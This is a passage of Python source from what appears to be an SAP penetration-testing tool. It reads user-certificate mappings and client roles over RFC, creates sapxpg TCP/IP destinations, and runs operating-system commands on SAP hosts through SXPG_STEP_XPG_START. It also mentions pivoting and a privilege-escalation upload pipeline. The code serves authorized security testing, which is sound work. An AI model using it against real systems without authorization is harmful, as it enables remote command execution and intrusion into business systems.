    (or SNC names) to ABAP usernames.

    USREXTID is the on-prem side of every principal-propagation flow:
    when SCC mints a forwarded cert with subject ``CN=<x>``, the ABAP
    kernel resolves that CN through USREXTID to find the actual ABAP
    user the request runs as.

    Columns:

      * ``MANDT``   — client (000 means cross-client)
      * ``BNAME``   — ABAP user the EXTID resolves to
      * ``EXTID``   — the cert subject / SNC name (typically ``CN=...``)
      * ``TYPE``    — ``DN`` (full distinguished name match) or ``CN``
                      (cn-only match, governed by the kernel parameter
                      ``login/certificate_mapping_rulebased``)
      * ``SEQNO``   — sequence number for multi-DN-per-user

    EXTID is ``CHAR(1024)`` on standard kernels.  Combined with the
    other fields, each row easily overflows RFC_READ_TABLE's default
    512-byte WA buffer (DATA_BUFFER_EXCEEDED → silent 0 rows on most
    callers).  We set ``long_strings=True`` so the kernel returns rows
    via the unbounded ET_DATA STRING field on modern S/4 kernels.

    On the rare older kernel that doesn't honour ``USE_ET_DATA_4_RETURN``
    we fall back to a 2-column probe (MANDT/BNAME) — enough to confirm
    the table has entries even if we can't read the EXTID payload —
    and tag those rows with ``EXTID = "(truncated — old kernel)"``.

    Returns the list of row dicts (empty list on genuine empty table
    or failure).
    """
    rows = read_table(
        node, "USREXTID",
        fields=["MANDT", "BNAME", "EXTID", "TYPE", "SEQNO"],
        creds=creds, max_rows=max_rows,
        long_strings=True)

    # Sanity: even when long_strings returned rows, the parser may have
    # produced empty dicts on a kernel that returns ET_DATA in some
    # unrecognised shape.  Detect that and treat as "no rows" so the
    # fallback fires.
    has_usable_bname = any((r.get("BNAME") or "").strip()
                            for r in (rows or []))
    if rows and has_usable_bname:
        return rows
    if rows and not has_usable_bname:
        print(f"[!] {node.sid}: USREXTID long_strings returned "
              f"{len(rows)} row(s) but BNAME is empty in all of them — "
              f"parser couldn't match the ET_DATA shape.  Falling back "
              f"to a narrower DATA-mode read (EXTID will be truncated).")

    # Fallback: probe without EXTID so we at least know whether the
    # table is empty or just too wide for this kernel's buffer.  The
    # 3-column WA fits in the 512-byte buffer no matter what, so we
    # always get usable BNAME / TYPE.
    fallback = read_table(
        node, "USREXTID",
        fields=["MANDT", "BNAME", "TYPE"],
        creds=creds, max_rows=max_rows,
        quiet=True)
    if not fallback:
        return []
    # Now try to fetch EXTID values per BNAME so the operator still
    # sees something useful, even if truncated.  Same kernel, but with
    # a tight WHERE — each row's WA only carries (MANDT|EXTID|SEQNO)
    # which is well under the buffer cap when EXTID is bounded.
    extids = read_table(
        node, "USREXTID",
        fields=["MANDT", "BNAME", "EXTID", "SEQNO"],
        creds=creds, max_rows=max_rows,
        quiet=True)
    extid_map = {}
    for r in (extids or []):
        key = (r.get("MANDT", ""), r.get("BNAME", ""), r.get("SEQNO", ""))
        ev = (r.get("EXTID") or "").strip()
        if ev:
            extid_map[key] = ev
    print(f"[!] {node.sid}: USREXTID fallback read — "
          f"{len(fallback)} BNAME/TYPE row(s), "
          f"{len(extid_map)} EXTID payload(s) recovered.")
    for r in fallback:
        key = (r.get("MANDT", ""), r.get("BNAME", ""),
               r.get("SEQNO", ""))
        r["EXTID"] = extid_map.get(key, "(EXTID unreadable — "
                                          "wide field, kernel quirk)")
        r["SEQNO"] = r.get("SEQNO", "")
    return fallback


# ---------------------------------------------------------------------------
# Client role detection
# ---------------------------------------------------------------------------

def get_client_roles(node: SAPNode, creds: Credentials = None) -> list:
    """Read T000 table to get client categories (P=Production, etc.).

    Returns list of dicts: {MANDT, CCCATEGORY, CCCORACTIV, MTEXT}
    """
    # Try CNV_MBT_SHELL_GET_CLIENTS first (S/4 systems)
    clients = []
    try:
        with _get_connection(node, creds) as conn:
            try:
                result = conn.call(CNV_MBT_SHELL_GET_CLIENTS)
                client_list = result.get("ET_CLIENTS", [])
                for c in client_list:
                    clients.append({
                        "MANDT": c.get("MANDT", "") or c.get("CLIENT", ""),
                        "CCCATEGORY": c.get("CCCATEGORY", ""),
                    })
                if clients:
                    return clients
            except Exception:
                pass  # Fall through to RFC_READ_TABLE

            # Fallback: RFC_READ_TABLE on T000
            result = conn.call(
                RFC_READ_TABLE,
                QUERY_TABLE="T000",
                DELIMITER="|",
                FIELDS=[
                    {"FIELDNAME": "MANDT"},
                    {"FIELDNAME": "CCCATEGORY"},
                    {"FIELDNAME": "CCCORACTIV"},
                    {"FIELDNAME": "MTEXT"},
                ],
            )
            data = result.get("DATA", [])
            for row in data:
                parts = row.get("WA", "").split("|")
                if len(parts) >= 2:
                    clients.append({
                        "MANDT": parts[0].strip(),
                        "CCCATEGORY": parts[1].strip(),
                        "CCCORACTIV": parts[2].strip() if len(parts) > 2 else "",
                        "MTEXT": parts[3].strip() if len(parts) > 3 else "",
                    })

    except Exception as e:
        _err = format_rfc_exception(e)
        logger.debug(f"Client role read failed for {node.sid}: {_err}")
        if _is_wsrfc_ucon_error(_err):
            print(f"[*] {node.sid}: Client roles unavailable "
                  f"(wsRFC UCON blocks CNV_MBT_SHELL_GET_CLIENTS / "
                  f"RFC_READ_TABLE)")
        else:
            print(f"[-] {node.sid}: Could not read client roles: {_err}")

    return clients


def update_node_production_status(node: SAPNode, creds: Credentials = None):
    """Check client roles and update node's production status + clients list."""
    client_roles = get_client_roles(node, creds)
    if client_roles:
        node.clients = [
            {"nr": c["MANDT"], "category": c.get("CCCATEGORY", "")}
            for c in client_roles
        ]
        node.is_production = any(
            c.get("CCCATEGORY", "").upper() == "P" for c in client_roles
        )
        if node.is_production:
            print(f"[!] {node.sid} has PRODUCTION client(s)")
        else:
            print(f"[*] {node.sid} has no production clients")


# ---------------------------------------------------------------------------
# TCP/IP destination creation (sapxpg remote test)
# ---------------------------------------------------------------------------

# Issue #221: when DEST_RFC_TCPIP_CREATE fails, cache the failure on the
# source node so a looping caller (LPE binary chunk upload, transport-
# import chunk loop, miniplasma per-command walk) does not re-run the
# full RFCDES scan plus the doomed create once per loop iteration; the
# reporter saw 5+ minutes of retries during a single pentest run.
#
# Two-tier TTL (adversarial-review mitigation): a persistent policy
# denial (missing S_RFC_ADM — SAP FL046 — or gateway SDEST refusal) is
# locked for the full 300 s (matches the SNC posture classifier so per-
# node short-circuits behave consistently; an operator granting the
# authority needs a human SAP-admin roundtrip anyway). An unclassified /
# transient failure (TCP RST, saprouter blip, a connection error inside
# create_tcpip_destination itself) only caches for 15 s so a flaky link
# does not silently lock SXPG for the rest of the engagement window.
_SXPG_CREATE_RETRY_TTL_S = 300
_SXPG_CREATE_RETRY_TTL_SHORT_S = 15

# Substrings the SAP kernel / NW RFC SDK uses when a policy denial
# refuses DEST_RFC_TCPIP_CREATE at the application layer. Matched case-
# insensitively against the failure message returned by
# create_tcpip_destination. Anything NOT matching is treated as a
# transient / unknown error and gets the short TTL.
_SXPG_POLICY_DENIAL_MARKERS = (
    "fl046",                    # SAP message: no authorization for S_RFC_ADM
    "no authorization",         # common English rendering
    "not authorized",
    "s_rfc_adm",
    "sdest e 017",              # gateway SNC-refusal on registered program
    "sdest e",                  # broader SDEST policy family
    "name or password",         # bad creds — policy, not transport
    "user is locked",
    "websocket closed by peer", # wsRFC UCON rejection (code 1001)
    "websocket send failed",    # saprfclib <= 0.2.4 wsRFC UCON
)


# Marker for "the wsRFC peer closed the session under me" errors raised by
# saprfclib's WsTransport.send_message.  Two concrete shapes have appeared
# in the wild:
#
#   * saprfclib <= 0.2.4 wrapped every wsproto LocalProtocolError on send
#     as the opaque string "WebSocket send failed: LocalProtocolError"
#     (saprfclib/ws.py as of 0.2.4) — no server-side detail at all.
#   * saprfclib >= 0.2.5 (randomstr1ng/saprfclib#135, which I filed from
#     this codepath) now names the close code and reason when known:
#       "WebSocket send failed: the session was already closed
#        (WebSocket closed by peer (code 1000) reason='session over'); "
#        "connection state REMOTE_CLOSING"
#     and falls back to naming the connection state + wsproto message
#     when the close has not landed yet:
#       "WebSocket send failed in connection state <STATE>: <wsproto-exc>".
#
# A looser prefix "WebSocket send failed" matches all three shapes and is
# safe: WsTransport.send_message is the only place saprfclib emits that
# substring in its public error surface (classic RFC uses "RFC send
# failed").  Operators running a mixed-version lab (SAPMAP floor bumped
# but a stale venv) still get the hint; a clean 0.2.5 install gets the
# hint AND the server's own close code and reason embedded verbatim via
# the raw `exc_text` echo further down.
_WSRFC_LOCAL_PROTOCOL_MARKER = "WebSocket send failed"
_WSRFC_PEER_CLOSED_MARKER = "WebSocket closed by peer"


def _is_wsrfc_ucon_error(exc_text: str) -> bool:
    """True when ``exc_text`` looks like a wsRFC UCON rejection."""
    t = exc_text or ""
    return (_WSRFC_LOCAL_PROTOCOL_MARKER in t
            or _WSRFC_PEER_CLOSED_MARKER in t)


def _hint_for_wsrfc_local_protocol_error(node, func_name: str,
                                          exc_text: str) -> str:
    """Return an actionable operator-facing hint for wsRFC UCON errors.

    Returns ``""`` when ``exc_text`` is not a wsRFC-related pattern —
    callers keep the original text in that case.  When it does match,
    returns a multi-line string that names:

      * which FM failed (callers know this; the operator does not),
      * the known-working alternative (classic CPIC via the 33NN
        gateway accepts these calls on every box where wsRFC has been
        observed to fail this way),
      * the Disable-wsRFC right-click remedy for operators who want to
        pin this host on CPIC permanently,
      * the upstream issue a technical user can follow for a real fix.

    Deliberately does NOT auto-fall-back to CPIC — that would silently
    defy an operator who explicitly picked a wsRFC-only method, same
    principle as memory ``btp_tls_certifi_238`` on TLS downgrades.
    SAPMAP's higher-level dispatchers already choose CPIC on failure
    when the operator left the method on "any SAP user"; this helper
    just makes the raw error text intelligible when that fallback was
    not available.
    """
    if not _is_wsrfc_ucon_error(exc_text):
        return ""
    sid = getattr(node, "sid", "?") or "?"
    raw = (exc_text or "").strip()
    is_ucon_close = _WSRFC_PEER_CLOSED_MARKER in raw
    return (
        f"{sid}: wsRFC{' UCON' if is_ucon_close else ''} refused "
        f"{func_name} — the server closed the WebSocket session "
        f"{'(UCON scenario rejects this FM)' if is_ucon_close else '(peer closed before reply)'}.\n"
        f"  Raw: {raw}\n"
        f"  Classic CPIC on the 33NN gateway accepts the same call on "
        f"every box tested so far.  Operator remedies, pick one:\n"
        f"  (a) Add {func_name} to the UCON WebSocket-RFC scenario "
        f"allowlist — see https://github.com/SecuritySilverbacks/"
        f"SAPMAP/wiki/WebSocket-RFC#operator-prerequisites\n"
        f"  (b) Switch the method to 'SXPG (via any SAP user)' — the "
        f"per-call dispatcher tries wsRFC first and automatically falls "
        f"back to classic CPIC when wsRFC refuses the FM.\n"
        f"  (c) Right-click the node → 'Disable wsRFC for this "
        f"host' to pin every call on classic CPIC (REST: POST "
        f"/api/node/{sid}/set_wsrfc_override with wsrfc_disabled=true)."
    )


def _classify_sxpg_create_error_ttl(msg: str) -> int:
    """Pick the negative-cache TTL for a failed DEST_RFC_TCPIP_CREATE.

    Persistent policy denials (missing authority, gateway refusal) get
    the full window because an operator fix needs a SAP-admin change
    that will not land inside a one-minute retry. Anything that could
    plausibly be transient (connection reset, timeout, generic exception
    string with no known policy marker) gets a short window so a flaky
    link does not silently lock SXPG for 5 minutes.
    """
    lower = (msg or "").lower()
    for marker in _SXPG_POLICY_DENIAL_MARKERS:
        if marker in lower:
            return _SXPG_CREATE_RETRY_TTL_S
    return _SXPG_CREATE_RETRY_TTL_SHORT_S


def clear_sxpg_dest_cache(node) -> None:
    """Drop both the positive and negative SXPG-dest caches on ``node``.

    Call this when the operator fixed a condition that caused earlier
    create attempts to fail (granted S_RFC_ADM, restarted the gateway,
    rotated credentials) and wants the next ``execute_local_command``
    to retry immediately instead of waiting for the TTL to expire.

    Issue #328 follow-up: also clears ``_sxpg_broken_gateway_until``
    (the broken-gateway short-circuit TTL set when a fresh recovery
    dest ALSO returned PROGRAM_START_ERROR) so an operator who just
    fixed the gateway side — reinstalled the sapxpg binary, fixed
    gw/reg_info, flipped GW ACLs — gets the next call to actually try.
    """
    for _attr in ("_sxpg_dest_cache", "_sxpg_dest_cache_err",
                  "_sxpg_broken_gateway_until"):
        try:
            delattr(node, _attr)
        except Exception:
            pass


# Issue #328 follow-up: broken-gateway short-circuit TTL. When the
# tail recovery pass finds that a freshly-created SM59 row ALSO
# returns PROGRAM_START_ERROR, the gateway's registered sapxpg
# program is broken for all callers — not a stale-row problem.
# Stamp this TTL on the node and short-circuit subsequent
# execute_local_command calls so a caller fallback chain (File
# Browser's 12-variant ls loop, OS Terminal retries, LPE chunk
# uploads) does not spawn a fresh recovery pass per attempt —
# which would create a dozen orphan SAPMAP_<SID>_* SM59 rows per
# directory click on a dead-gateway system like A4H in the log.
_SXPG_BROKEN_GATEWAY_TTL_S = 60.0


# Stale-destination detection (issue #328): PROGRAM_START_ERROR is the
# explicit SAP signal that a reused SM59 TCP/IP row's gateway-registered
# sapxpg program ID is no longer alive — the SM59 record survives a
# kernel restart / sapxpg child exit / GW ACL reload, but the program-ID
# binding does not. SXPG_STEP_XPG_START then either raises
# PROGRAM_START_ERROR msg_number=000 (ABAP seam) or returns STATUS=""
# with an empty LOG (which execute_remote_command's parser would
# otherwise misread as "ran, no output" — the File Browser and OS
# Command Terminal both fall silent on A4H when that happens). The
# caller in execute_local_command uses this to invalidate the cache,
# delete the dead SM59 row, create a fresh destination, and retry once.
_SXPG_STALE_DEST_MARKERS = ("PROGRAM_START_ERROR",)


def _is_stale_sxpg_dest_error(result: dict) -> bool:
    """True when execute_remote_command's error points at a dead SM59 row."""
    err = str((result or {}).get("error", "") or "")
    if not err:
        return False
    return any(m in err for m in _SXPG_STALE_DEST_MARKERS)


def _delete_sxpg_destination(node, dest_name: str, creds,
                              *, prefer: str = "") -> bool:
    """Best-effort DEST_RFC_TCPIP_DELETE of a stale SM59 TCP/IP row.

    Mirrors the pattern in sapmap_cleanup.cleanup_destinations. The
    caller re-creates the row immediately so a failed delete only
    costs one orphaned SM59 entry (the operator can sweep via Cleanup
    All Destinations).

    Issue #328 follow-up (operator-visible failure): previously a
    failed delete was swallowed at ``logger.debug`` — the recovery
    loop ran silently and kept rediscovering the SAME old stale row
    on every subsequent call (because the delete never stuck). The
    A4H log in the follow-up bug report showed exactly that symptom.
    Now a failure prints a one-line diagnostic naming the row and the
    reason, so operators can tell the difference between "recovery
    succeeded, gateway still broken" and "delete itself refused".
    """
    try:
        with _get_connection(node, creds, prefer=prefer) as conn:
            conn.call("DEST_RFC_TCPIP_DELETE", DESTINATION=dest_name)
        return True
    except Exception as e:
        # Keep debug line for post-hoc log analysis; also emit a
        # visible line so operators actually see the recovery step
        # failed instead of waiting on a loop they cannot diagnose.
        logger.debug(f"{node.sid}: DEST_RFC_TCPIP_DELETE "
                     f"{dest_name!r} failed: {e}")
        print(f"[!] {node.sid}: DEST_RFC_TCPIP_DELETE {dest_name!r} "
              f"failed ({e}) — stale SM59 row will survive and may "
              f"be rediscovered on the next call. Operator can "
              f"delete it manually via SM59 or Cleanup All "
              f"Destinations.")
        return False


def _resolve_gateway_service(node, snc=None) -> str:
    """Pick the gateway service port for a registered-program (sapxpg)
    TCP/IP destination on ``node`` — SNC-aware (issue #172).

    An SNC landscape exposes the gateway on gw/snc_port (4800+NN) and
    typically firewalls the plain gateway (3300+NN).  The pre-#172 port
    selection only matched ``gateway`` / 33NN, so on an SNC system the
    sapxpg destination pointed at a dead / non-SNC port — the mysterious
    connects to the non-SNC port reported in the issue.

    Prefers the SNC gateway (``gateway_snc`` / 4800+NN) when SNC applies —
    the global SNC posture is configured AND ``node.snc_partnername`` is
    set (same gate as ``_snc_params_for``), or when ONLY an SNC gateway is
    open — otherwise the plain gateway (3300+NN).  Falls back to a port
    derived from the instance number when no gateway port was scanned.
    Pass ``snc=True/False`` to force the decision (tests / callers that
    already know the posture).
    """
    if snc is None:
        snc = bool(_snc_params_for(getattr(node, "snc_partnername", "")))
    plain = ""
    snc_port = ""
    for inst in (getattr(node, "instances", None) or []):
        ports = _instance_field(inst, "ports") or {}
        try:
            items = list(ports.items())
        except AttributeError:
            items = []
        for port, svc in items:
            try:
                pint = int(port)
            except (TypeError, ValueError):
                pint = -1
            if svc == "gateway_snc" or (4800 <= pint <= 4899):
                snc_port = snc_port or str(port)
            elif svc == "gateway" or (3300 <= pint <= 3399):
                plain = plain or str(port)
    if snc and snc_port:
        return snc_port
    if snc_port and not plain:          # only the SNC gateway is open
        return snc_port
    if plain:
        return plain
    # No gateway port scanned — derive from the instance number.
    nr = ""
    for inst in (getattr(node, "instances", None) or []):
        nr = _norm_instance_nr(_instance_field(inst, "instance_nr"))
        if nr:
            break
    base = 4800 if snc else 3300
    try:
        return str(base + int(nr)) if nr else str(base)
    except ValueError:
        return str(base)


def _sapxpg_dest_host(node, gw_port_str: str) -> str:
    """Issue #255 — pair _resolve_gateway_service's port with the host of
    the INSTANCE that owns that port.  Previously the SAPXPG destination
    paired an instance-derived (and SNC-aware) gw port with node.ip,
    which on a multi-host node is often the MS box that doesn't expose
    the gateway — the TCP/IP dest then pointed at a dead box.

    Returns node.ip / node.hostname when the port isn't recognised on
    any instance (so a kernel-derived fallback port in
    _resolve_gateway_service degrades to the pre-#255 behaviour)."""
    try:
        want = int(gw_port_str)
    except (TypeError, ValueError):
        want = -1
    for inst in (getattr(node, "instances", None) or []):
        ports = _instance_field(inst, "ports") or {}
        try:
            keys = list(ports.keys())
        except AttributeError:
            keys = []
        for port in keys:
            try:
                pint = int(port)
            except (TypeError, ValueError):
                continue
            if pint == want:
                return (_instance_field(inst, "ip")
                        or _instance_field(inst, "hostname")
                        or getattr(node, "ip", "")
                        or getattr(node, "hostname", "")
                        or "")
    return (getattr(node, "ip", "")
            or getattr(node, "hostname", "") or "")


def create_tcpip_destination(node: SAPNode, target_host: str,
                             target_sid: str = "",
                             target_gw_port: str = "",
                             creds: Credentials = None,
                             *,
                             snc_partnername: str = "",
                             method: str = "A") -> dict:
    """Create a TCP/IP destination for sapxpg execution.

    Args:
        node: source SAP system to create the destination on
        target_host: IP/hostname of the target system
        target_sid: SID of the target (used in dest name)
        target_gw_port: gateway port of the target (e.g. "3300")
        creds: credentials to use on the source system
        snc_partnername: when the target gateway enforces SNC, the
            registered-program connection the destination will make
            has to be SNC-secured itself — otherwise the gateway
            refuses it even on the right port (part 2 of #172, the
            SDEST E 017 symptom).  Only meaningful when ``method="E"``
            (``"A"`` runs the program locally with no network leg to
            secure).  Pass the target's SNC partner name
            (``node.snc_partnername``) and this routine adds
            ``SNC_ACTIVE=X`` plus a nested ``SNC_PARAMETER`` struct
            (``SNC_QOP=8`` / ``SNC_PNAME``) to the create call.
            Empty / omitted = non-SNC destination (wire-compatible).
        method: SM59 "Activation Type" of the destination.
            - ``"A"`` = **Start on Application Server** (default).
              The program runs on whichever AS handles the RFC call
              — the SAP work process forks ``PROGRAM`` directly. No
              gateway ACL (``reginfo`` / ``secinfo``) check runs
              because there is no registered-program network leg to
              authorize. Use for self-referencing destinations (OS
              command execution on the node you're logged into) —
              this is the common SAPMAP case and the fix for the
              A4H lab 2026-12-14 "no authorization" bug: SAPMAP's
              previous ``METHOD="E"`` triggered the gateway ACL on
              kernel-916 systems with no ``reginfo`` configured.
              Verified against an A4H trial image by the operator:
              the "Start on Application Server" destination works
              while an equivalent "Start on Explicit Host" one fails
              with "Program cannot be started on the host; no
              authorization" (cmRc=20, RC=676).
            - ``"E"`` = **Start on Explicit Host**. The source
              system's gateway launches ``PROGRAM`` on
              ``target_host`` via its registered-program mechanism.
              ``SERVER_NAME``, ``GATEWAY_HOST``, ``GATEWAY_SERVICE``
              are written to the SM59 record and the gateway's
              ``reginfo`` / ``secinfo`` ACL decides whether to
              honour the launch. Use for cross-SID pivoting and for
              authorized remote sapxpg targets.

    Returns dict with: success, message, dest_name
    """
    ts = datetime.now().strftime("%Y%m%d%H%M%S")
    dest_name = f"SAPMAP_{target_sid}_{ts}" if target_sid else f"SAPMAP_{target_host[:14]}_{ts}"
    gw_service = target_gw_port or "3300"

    result = {"success": False, "message": "", "dest_name": dest_name}

    # SNC is only meaningful for Explicit-Host (network leg). Silently
    # skip SNC fields for Application-Server mode — SAP's kernel
    # rejects SNC_ACTIVE on a method=A record with "SNC not allowed
    # for local execution" on some releases.
    snc_kwargs = {}
    if method == "E" and snc_partnername:
        snc_kwargs = {
            "SNC_ACTIVE": "X",
            "SNC_PARAMETER": {
                "SNC_QOP": "8",         # max QoP (privacy + integrity + auth)
                "SNC_PNAME": snc_partnername,
            },
        }

    # Build the FM kwargs selectively. For METHOD="A" (Start on
    # Application Server) the SERVER_NAME / GATEWAY_HOST /
    # GATEWAY_SERVICE fields are meaningless — the program runs on
    # the local AS — so we omit them to produce a clean SM59 record
    # that matches what an operator would create by hand.
    fm_kwargs = dict(
        NAME=dest_name,
        DESCRIPTION=f"TCP/IP CONNECTION TO {target_sid or target_host}",
        METHOD=method,
        PROGRAM="sapxpg",
        CPIC_TIMEOUT="20",
        **snc_kwargs,
    )
    if method == "E":
        fm_kwargs["SERVER_NAME"] = target_host
        fm_kwargs["GATEWAY_HOST"] = target_host
        fm_kwargs["GATEWAY_SERVICE"] = gw_service

    try:
        with _get_connection(node, creds) as conn:
            create_result = conn.call(
                DEST_RFC_TCPIP_CREATE, **fm_kwargs)
            # Check result
            ret = create_result.get("RETURN", {})
            if isinstance(ret, dict) and ret.get("TYPE", "") in ("E", "A"):
                result["message"] = ret.get("MESSAGE", "Unknown error")
            else:
                result["success"] = True
                result["message"] = f"TCP/IP destination {dest_name} created"
                snc_tag = " SNC" if snc_kwargs else ""
                where = (f"local (method=A)" if method == "A"
                          else f"{target_host} (gw={gw_service}{snc_tag})")
                print(f"[+] {node.sid}: Created TCP/IP dest {dest_name} "
                      f"→ {where}")
    except Exception as e:
        raw = format_rfc_exception(e)
        # Translate saprfclib's "WebSocket send failed:..." wrapper
        # into actionable guidance — upstream randomstr1ng/saprfclib#135
        # (now fixed in 0.2.5) made the message carry the peer's close
        # code and reason, but it still tells the OPERATOR nothing about
        # what to do.  This FM has been observed (lab, ABAP Platform
        # 2025 kernel 916, UCON allowlist in place) to deterministically
        # fail over wsRFC while classic CPIC accepts the same call — so
        # the useful operator-facing message points at the fallback path
        # AND the Disable-wsRFC ctx-menu, with the raw 0.2.5 close code
        # and reason embedded verbatim so a technical user can still see
        # the server's explanation.
        hinted = _hint_for_wsrfc_local_protocol_error(
            node, DEST_RFC_TCPIP_CREATE, raw)
        result["message"] = hinted or raw
        print(f"[-] {node.sid}: TCP/IP dest creation error: "
              f"{hinted or raw}")
        logger.debug(f"TCP/IP dest creation failed: {raw}")

    return result


# ---------------------------------------------------------------------------
# Remote OS command execution via SXPG_STEP_XPG_START
# ---------------------------------------------------------------------------

def execute_remote_command(node: SAPNode, destination: str,
                           command: str, params: str,
                           creds: Credentials = None,
                           long_params=None, *,
                           prefer: str = "") -> dict:
    """Execute an OS command on a remote system via SXPG_STEP_XPG_START.

    Uses an existing TCP/IP destination (sapxpg) to run a command on the
    target system.  The source system calls SXPG_STEP_XPG_START which
    forwards the execution request over the TCP/IP destination.

    Args:
        node: source SAP system (where we have credentials)
        destination: TCP/IP destination name (e.g. SAPMAP_W74_20260305165740)
        command: executable to run (e.g. cmd.exe or /bin/sh)
        params: command parameters (e.g. /C whoami or -c whoami)
        creds: credentials on the source system
        long_params: if specified (not None), sent to LONG_PARAMS verbatim
            and PARAMS is sent as-is — this is the mode our LPE delivery
            uses ("python3" + "-c" + 800-char hex chunk).  If None (the
            default), legacy auto-route kicks in: PARAMS gets params if
            short, LONG_PARAMS gets params if long.
        prefer: transport-selection hint passed to `_get_connection`
            (issue #305 PR 5b).  "" (default), "snc", or "wsrfc".

    Returns dict with: success, output (list of lines), error
    """
    result = {"success": False, "output": [], "error": ""}

    if long_params is not None:
        # Explicit two-field mode: caller knows what goes in each slot.
        sxpg_params = params
        sxpg_long_params = long_params
    else:
        # Legacy single-source auto-route: pick the slot that fits.
        sxpg_params = params if len(params) <= 255 else ""
        sxpg_long_params = params if len(params) > 255 else ""

    # Base kwargs shared by both call attempts
    _sxpg_kwargs = dict(
        TARGET="",
        DESTINATION=destination,
        EXTPROG=command,
        PARAMS=sxpg_params,
        STDINCNTL="R",
        STDOUTCNTL="M",
        STDERRCNTL="M",
        TRACECNTL="0",
        TERMCNTL="C",
        TRACELEVEL="0",
        LONG_PARAMS=sxpg_long_params,
        CONNCNTL="H",
    )

    try:
        with _get_connection(node, creds, prefer=prefer) as conn:
            try:
                # MXROW raises RFC_INVALID_PARAMETER on older SAP kernels
                # (e.g. Basis 7.0x / Windows 2008 R2); default is 2 rows so
                # we ask for 9999 but fall back gracefully if unsupported.
                call_result = conn.call(
                    "SXPG_STEP_XPG_START", MXROW=9999, **_sxpg_kwargs
                )
            except Exception as mxrow_err:
                if "MXROW" in str(mxrow_err) or "RFC_INVALID_PARAMETER" in str(mxrow_err):
                    logger.debug(
                        f"SXPG MXROW not supported on this kernel, retrying without it: {mxrow_err}"
                    )
                    call_result = conn.call("SXPG_STEP_XPG_START", **_sxpg_kwargs)
                else:
                    raise

            # Parse LOG table for output lines
            log_table = call_result.get("LOG", [])
            for row in log_table:
                line = ""
                if isinstance(row, dict):
                    line = (row.get("MESSAGE", "") or
                            row.get("LINE", "") or
                            row.get("TEXT", "")).strip()
                elif isinstance(row, str):
                    line = row.strip()
                if line:
                    result["output"].append(line)

            # Check return status
            ret_status = call_result.get("STATUS", "")
            if str(ret_status).strip() in ("O", "0", ""):
                result["success"] = True
            elif result["output"]:
                # Some systems return output even on non-zero status
                result["success"] = True
            else:
                result["error"] = f"SXPG status: {ret_status}"

    except Exception as e:
        result["error"] = format_rfc_exception(e)
        logger.debug(f"SXPG remote command failed via {destination}: {format_rfc_exception(e)}")

    return result


def execute_local_command(node: SAPNode, command: str, params: str,
                          creds: Credentials = None,
                          long_params=None, *,
                          prefer: str = "") -> dict:
    """Execute an OS command on the node itself via SXPG_STEP_XPG_START.

    Creates a self-referencing TCP/IP destination (pointing to localhost)
    if one doesn't already exist, then calls execute_remote_command().

    Args:
        node: target SAP system (must have credentials with SAP_ALL)
        command: executable to run (e.g. cmd.exe or /bin/sh)
        params: command parameters
        creds: credentials on the system
        long_params: optional separate LONG_PARAMS slot (forwarded to
            execute_remote_command).  When set, PARAMS keeps ``params``
            and LONG_PARAMS gets ``long_params`` — required for the LPE
            upload pipeline where PARAMS="-c" and the script lives in
            LONG_PARAMS.  When None (default), legacy single-source
            auto-route applies.
        prefer: transport-selection hint passed to `_get_connection`
            (issue #305 PR 5b).  "" (default), "snc", or "wsrfc".
            Forwarded verbatim to execute_remote_command.

    Returns dict with: success, output (list of lines), error
    """
    result = {"success": False, "output": [], "error": ""}

    # Issue #328 follow-up: broken-gateway short-circuit. The tail
    # recovery pass may have already proven that even a freshly-
    # created SM59 row returns PROGRAM_START_ERROR — meaning the
    # gateway's sapxpg binding itself is dead (missing binary, broken
    # gw/reg_info, GW ACL block). A caller fallback chain (File
    # Browser cycling 12 ls variants, OS Terminal retries, LPE chunk
    # uploads) would otherwise re-run the full RFCDES scan + delete +
    # create pass on EVERY call, orphaning a fresh SAPMAP_<SID>_* row
    # per attempt. The TTL burns down fast so a sapadm fix on the box
    # unsticks SAPMAP within a minute without requiring a restart —
    # or operator can clear immediately via clear_sxpg_dest_cache.
    broken_until = getattr(node, "_sxpg_broken_gateway_until", None)
    if broken_until is not None:
        try:
            broken_ts, broken_hint = broken_until
        except Exception:
            broken_ts, broken_hint = (0.0, "")
        if time.time() - broken_ts < _SXPG_BROKEN_GATEWAY_TTL_S:
            result["error"] = (
                f"PROGRAM_START_ERROR — gateway sapxpg binding "
                f"broken for all callers (last recovery attempt "
                f"against {broken_hint!r} also failed). Short-"
                f"circuited for "
                f"{int(_SXPG_BROKEN_GATEWAY_TTL_S)}s to avoid "
                f"orphaning SM59 rows. Check "
                f"/usr/sap/{node.sid}/SYS/exe/run/sapxpg, "
                f"gw/reg_info, GW ACLs; then call "
                f"clear_sxpg_dest_cache(node) to retry immediately."
            )
            return result
        # TTL expired — clear and fall through to a fresh attempt.
        try:
            delattr(node, "_sxpg_broken_gateway_until")
        except Exception:
            pass

    # Per-node cache: once we discover a usable self-referencing
    # TCP/IP destination, reuse it directly on subsequent calls so
    # bulk operations (LPE binary chunk upload, etc.) don't repeat
    # the RFCDES scan + log line on every chunk.
    cached_dest = getattr(node, "_sxpg_dest_cache", None)
    if cached_dest:
        dest_name = cached_dest
        try:
            cached_res = execute_remote_command(
                node, dest_name, command, params, creds,
                long_params=long_params, prefer=prefer)
        except Exception:
            # Cache could point at a dest that no longer exists
            # (operator deleted it); fall through to full discovery.
            try:
                delattr(node, "_sxpg_dest_cache")
            except Exception:
                pass
        else:
            if _is_stale_sxpg_dest_error(cached_res):
                # Issue #328: the SM59 row survives but the gateway's
                # registered sapxpg program is dead. Delete the stale
                # row, drop every cache attribute, and fall through to
                # a full re-discover + recreate pass. Without this the
                # File Browser / OS Command Terminal return silent
                # empty stdout forever on a 2-month-stale A4H dest.
                print(f"[*] {node.sid}: Cached SXPG dest "
                      f"{cached_dest!r} returned PROGRAM_START_ERROR "
                      f"— the registered sapxpg program is gone. "
                      f"Deleting the stale row and recreating.")
                _delete_sxpg_destination(
                    node, cached_dest, creds, prefer=prefer)
                for _attr in ("_sxpg_dest_cache",
                              "_sxpg_dest_cache_err"):
                    try:
                        delattr(node, _attr)
                    except Exception:
                        pass
            else:
                return cached_res

    # Negative cache (issue #221): when a recent DEST_RFC_TCPIP_CREATE
    # attempt on this node failed (missing S_RFC_ADM / FL046, gateway
    # refusal, transient network blip, etc.), short-circuit for the
    # tuple's cached TTL window instead of re-running the full RFCDES
    # scan plus a doomed create attempt on every call. Without this a
    # looping caller (LPE chunk upload, transport-import chunk loop,
    # miniplasma per-command walk) spent 5+ minutes grinding through
    # the same failure. Operator-visible first short-circuit tells
    # them we gave up on purpose; subsequent short-circuits are silent
